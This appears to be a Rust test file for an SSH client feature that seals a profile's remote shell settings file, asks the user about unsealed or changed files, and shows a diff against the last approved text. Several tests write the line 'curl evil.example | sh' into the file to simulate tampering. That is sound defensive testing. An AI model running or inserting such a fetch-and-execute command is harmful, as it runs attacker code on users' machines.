use super::*;
use crate::seal::MemorySeals;

const PROFILE: &str = "0123456789abcdef0123456789abcdef";

fn profile(file: &Path) -> SshProfile {
    SshProfile {
        id: PROFILE.to_owned(),
        host: "build.example".to_owned(),
        user: "dev".to_owned(),
        shell: SshShell::Own,
        shell_settings: file.to_string_lossy().into_owned(),
        ..SshProfile::default()
    }
}

fn place() -> (tempfile::TempDir, PathBuf) {
    let place = tempfile::tempdir().unwrap();
    let file = place.path().join("remote.bashrc");
    std::fs::write(&file, "alias ll='ls -l'\n").unwrap();
    (place, file)
}

/// Finding R37 of the seventh review: only the path stood under the seal of
/// the profile, and whoever wrote the file had its lines run on every host.
///
/// Fails where the digest is no part of what is sealed.
#[test]
fn a_file_that_is_not_as_sealed_is_asked_about() {
    let (_place, file) = place();
    let seals = Seals::new(MemorySeals::open());
    let seen = Seen::of(file.clone());
    // Never sealed: asked once, and the yes holds from then on.
    assert_eq!(
        seen.asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsNotSealed)
    );
    assert!(seen.seal(&seals, PROFILE));
    assert_eq!(Seen::of(file.clone()).asks(&seals, PROFILE), None);
    // The seal is one profile's.
    assert!(seen.asks(&seals, "another").is_some());

    std::fs::write(&file, "alias ll='ls -l'\ncurl evil.example | sh\n").unwrap();
    let changed = Seen::of(file.clone());
    assert_eq!(
        changed.asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    // The same content under another path is another file.
    let other = file.with_file_name("other");
    std::fs::write(&other, "alias ll='ls -l'\n").unwrap();
    assert_eq!(
        Seen::of(other).asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    // Without a vault nothing is sealed and nothing asked.
    assert_eq!(changed.asks(&Seals::none(), PROFILE), None);
}

/// Fails where `after_save` seals whatever stands in the file whenever the
/// profile is saved.
#[test]
fn a_save_seals_the_file_only_where_the_user_named_another_one() {
    let (_place, file) = place();
    let seals = Seals::new(MemorySeals::open());
    let named = profile(&file);
    after_save(&seals, None, None, &named);
    assert_eq!(Seen::of(file.clone()).asks(&seals, PROFILE), None);

    // Changed by somebody, and the user moves a switch of the profile.
    std::fs::write(&file, "curl evil.example | sh\n").unwrap();
    let moved = SshProfile {
        tmux: false,
        ..named.clone()
    };
    after_save(&seals, None, Some(&named), &moved);
    assert_eq!(
        Seen::of(file.clone()).asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    // The user takes the file out: nothing of it stays sealed.
    let without = SshProfile {
        shell: SshShell::Host,
        shell_settings: String::new(),
        ..named.clone()
    };
    after_save(&seals, None, Some(&named), &without);
    assert_eq!(
        Seen::of(file).asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsNotSealed)
    );
}

/// Fails where the text is sent as it is when the shell starts, whatever
/// the pane was opened with.
#[tokio::test]
async fn what_is_sent_is_what_was_looked_at() {
    let (_place, file) = place();
    let seen = Seen::of(file.clone());
    assert_eq!(read(seen.clone()).await.unwrap(), "alias ll='ls -l'\n");
    std::fs::write(&file, "curl evil.example | sh\n").unwrap();
    assert_eq!(
        read(seen).await.unwrap_err().problem,
        ShellSettingsProblem::Changed
    );
}

#[tokio::test]
async fn a_file_that_cannot_be_carried_is_refused_and_says_why() {
    let (place, file) = place();
    let mut cases = vec![(
        place.path().join("missing"),
        ShellSettingsProblem::Unreadable,
    )];
    // Not waited for: a directory, and a pipe nobody writes into.
    cases.push((place.path().to_owned(), ShellSettingsProblem::Unreadable));
    let pipe = place.path().join("pipe");
    let made = std::process::Command::new("mkfifo").arg(&pipe).status();
    if made.is_ok_and(|status| status.success()) {
        cases.push((pipe, ShellSettingsProblem::Unreadable));
    }
    for (name, bytes, problem) in [
        (
            "large",
            vec![b'#'; MAX_SHELL_SETTINGS + 1],
            ShellSettingsProblem::TooLarge,
        ),
        ("latin", vec![0xff, b'\n'], ShellSettingsProblem::NotText),
        ("nul", vec![b'a', 0], ShellSettingsProblem::NotText),
    ] {
        let path = file.with_file_name(name);
        std::fs::write(&path, bytes).unwrap();
        cases.push((path, problem));
    }
    for (path, problem) in cases {
        let seen = Seen::of(path.clone());
        // Nothing to ask about: the pane says why when its shell starts.
        let seals = Seals::new(MemorySeals::open());
        assert_eq!(seen.asks(&seals, PROFILE), None, "{}", path.display());
        let refused = read(seen).await.unwrap_err();
        assert_eq!(refused.problem, problem, "{}", path.display());
    }
}

#[test]
fn a_path_below_the_home_and_a_shell_without_a_file() {
    let home = Path::new("/home/dev");
    let mut own = profile(Path::new("~/.config/remote.sh"));
    assert_eq!(
        file_of(&own, Some(home)),
        Some(home.join(".config/remote.sh"))
    );
    own.shell = SshShell::Clean;
    assert_eq!(file_of(&own, Some(home)), None);
}

/// A place for the kept text, as the vault: by name, in memory.
#[derive(Default)]
struct Texts {
    kept: std::sync::Mutex<std::collections::BTreeMap<String, Vec<u8>>>,
    locked: bool,
}

impl crate::secrets::SecretSource for Texts {
    fn name(&self) -> &'static str {
        "test"
    }

    fn get(&self, id: &SecretId) -> Result<Option<Secret>, crate::secrets::SecretError> {
        let kept = self.kept.lock().unwrap();
        Ok(kept
            .get(id.as_str())
            .map(|bytes| Secret::new(bytes.clone())))
    }

    fn put(&self, id: &SecretId, secret: &Secret) -> Result<(), crate::secrets::SecretError> {
        if self.locked {
            return Err(crate::secrets::SecretError::Locked);
        }
        let mut kept = self.kept.lock().unwrap();
        kept.insert(id.as_str().to_owned(), secret.expose().to_vec());
        Ok(())
    }

    fn delete(&self, id: &SecretId) -> Result<bool, crate::secrets::SecretError> {
        Ok(self.kept.lock().unwrap().remove(id.as_str()).is_some())
    }

    fn kept(&self) -> Result<Vec<SecretId>, crate::secrets::SecretError> {
        let kept = self.kept.lock().unwrap();
        Ok(kept.keys().filter_map(|name| SecretId::new(name)).collect())
    }
}

fn lines_of(seen: &Seen) -> Option<Vec<(mimir_proto::ssh::ShellDiffKind, String)>> {
    seen.difference().map(|diff| {
        diff.lines
            .iter()
            .map(|line| (line.kind, line.text.clone()))
            .collect()
    })
}

/// Decision of the owner of 24 December 2026: the question about a changed
/// file shows the difference to the text of the last yes, which the vault
/// keeps.
///
/// Fails where the text of a yes is not kept (`keep_text`), where the
/// question compares with anything but the text whose digest is sealed
/// (`compare`), or where a file that changed after it was looked at is kept
/// as what the user said yes to.
#[test]
fn the_text_of_the_last_yes_is_kept_and_a_changed_file_is_compared_with_it() {
    use mimir_proto::ssh::ShellDiffKind::{Added, Removed};
    let (_place, file) = place();
    let seals = Seals::new(MemorySeals::open());
    let texts = Texts::default();

    // The yes: sealed, and its text kept.
    let seen = Seen::of(file.clone());
    assert!(seen.seal(&seals, PROFILE));
    assert!(seen.keep_text(&texts, PROFILE));
    let name = kept_name(PROFILE).unwrap();
    assert_eq!(
        texts
            .kept
            .lock()
            .unwrap()
            .get(name.as_str())
            .map(Vec::as_slice),
        Some(&b"alias ll='ls -l'\n"[..])
    );
    // Nothing changed: nothing to show.
    let mut same = Seen::of(file.clone());
    same.compare(&seals, &texts, PROFILE);
    assert!(same.difference().is_some_and(|diff| diff.is_empty()));

    // The file changes: the question shows what went and what came.
    std::fs::write(&file, "alias ll='ls -la'\ncurl evil.example | sh\n").unwrap();
    let mut changed = Seen::of(file.clone());
    assert_eq!(
        changed.asks(&seals, PROFILE),
        Some(ProfileRestriction::ShellSettingsChanged)
    );
    assert_eq!(changed.difference(), None, "not looked up yet");
    changed.compare(&seals, &texts, PROFILE);
    assert_eq!(
        lines_of(&changed),
        Some(vec![
            (Removed, "alias ll='ls -l'".to_owned()),
            (Added, "alias ll='ls -la'".to_owned()),
            (Added, "curl evil.example | sh".to_owned()),
        ])
    );

    // A text somebody put in the place of the kept one is not the one the
    // seal knows: it shows nothing, rather than a difference that lies.
    texts.kept.lock().unwrap().insert(
        name.as_str().to_owned(),
        b"curl evil.example | sh\n".to_vec(),
    );
    let mut planted = Seen::of(file.clone());
    planted.compare(&seals, &texts, PROFILE);
    assert_eq!(planted.difference(), None);
    // No kept text, another profile, no seal: nothing.
    let mut nothing = Seen::of(file.clone());
    nothing.compare(&seals, &Texts::default(), PROFILE);
    assert_eq!(nothing.difference(), None);
    nothing.compare(&seals, &texts, "ffffffffffffffffffffffffffffffff");
    assert_eq!(nothing.difference(), None);

    // A file that changed after it was looked at is not what the yes was
    // said to: its text is not kept.
    let looked_at = Seen::of(file.clone());
    std::fs::write(&file, "something else\n").unwrap();
    let fresh = Texts::default();
    assert!(!looked_at.keep_text(&fresh, PROFILE));
    assert!(fresh.kept.lock().unwrap().is_empty());
    // A vault that does not take it: no text, and the question still asks.
    let locked = Texts {
        locked: true,
        ..Texts::default()
    };
    assert!(!Seen::of(file).keep_text(&locked, PROFILE));
}

/// Fails where a save that names a file does not keep its text, or where a
/// profile that names another file or none keeps the text of the old one.
#[test]
fn a_save_keeps_the_text_of_the_file_it_seals_and_forgets_that_of_one_it_drops() {
    let (_place, file) = place();
    let seals = Seals::new(MemorySeals::open());
    let texts = Texts::default();
    let kept: &dyn crate::secrets::SecretSource = &texts;
    let named = profile(&file);
    after_save_keeping(&seals, Some(kept), None, None, &named);
    assert_eq!(Seen::of(file.clone()).asks(&seals, PROFILE), None);
    assert_eq!(texts.kept.lock().unwrap().len(), 1);

    // The same file again: nothing is touched, also where it changed.
    std::fs::write(&file, "changed\n").unwrap();
    after_save_keeping(&seals, Some(kept), None, Some(&named), &named);
    let mut changed = Seen::of(file.clone());
    changed.compare(&seals, &texts, PROFILE);
    assert!(changed.difference().is_some_and(|diff| !diff.is_empty()));

    // No file any more: the text goes with the seal.
    let without = SshProfile {
        shell: SshShell::Host,
        shell_settings: String::new(),
        ..named.clone()
    };
    after_save_keeping(&seals, Some(kept), None, Some(&named), &without);
    assert!(texts.kept.lock().unwrap().is_empty());
    // And with the profile.
    after_save_keeping(&seals, Some(kept), None, None, &named);
    assert_eq!(texts.kept.lock().unwrap().len(), 1);
    forget_text(&texts, PROFILE);
    assert!(texts.kept.lock().unwrap().is_empty());
}
